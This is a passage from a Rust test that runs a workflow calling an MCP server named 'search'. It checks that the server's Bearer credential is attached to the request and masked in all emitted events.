            .collect(),
    )));
    let outcome = runtime
        .run(&wf, &report, &mut DeterministicStamper::new(), &mut sink)
        .await
        .expect("the run");
    assert!(outcome.ok, "{:?}", outcome.records["t"].error);
    let lent = lent.lock().unwrap();
    let bound = (lent.last())
        .and_then(|scope| scope.connections.get("x"))
        .expect("the bound server's call is lent")
        .as_ref()
        .expect("its credential resolved");
    assert_eq!(bound.name, "search");
    assert_eq!(bound.call.credential().origin(), "https://mcp.example.com");
    assert_eq!(bound.call.credential().header(), "Authorization");
    assert_eq!(
        bound.call.credential().value().expose(),
        format!("Bearer {KEY}")
    );
    let events = format!("{:?}", sink.events());
    assert!(!events.contains(KEY), "the credential reaches no event");
    assert!(
        events.contains("echo ***"),
        "the answer reaches its event, the credential masked: {events}"
    );
    std::fs::remove_dir_all(&root).unwrap();
}
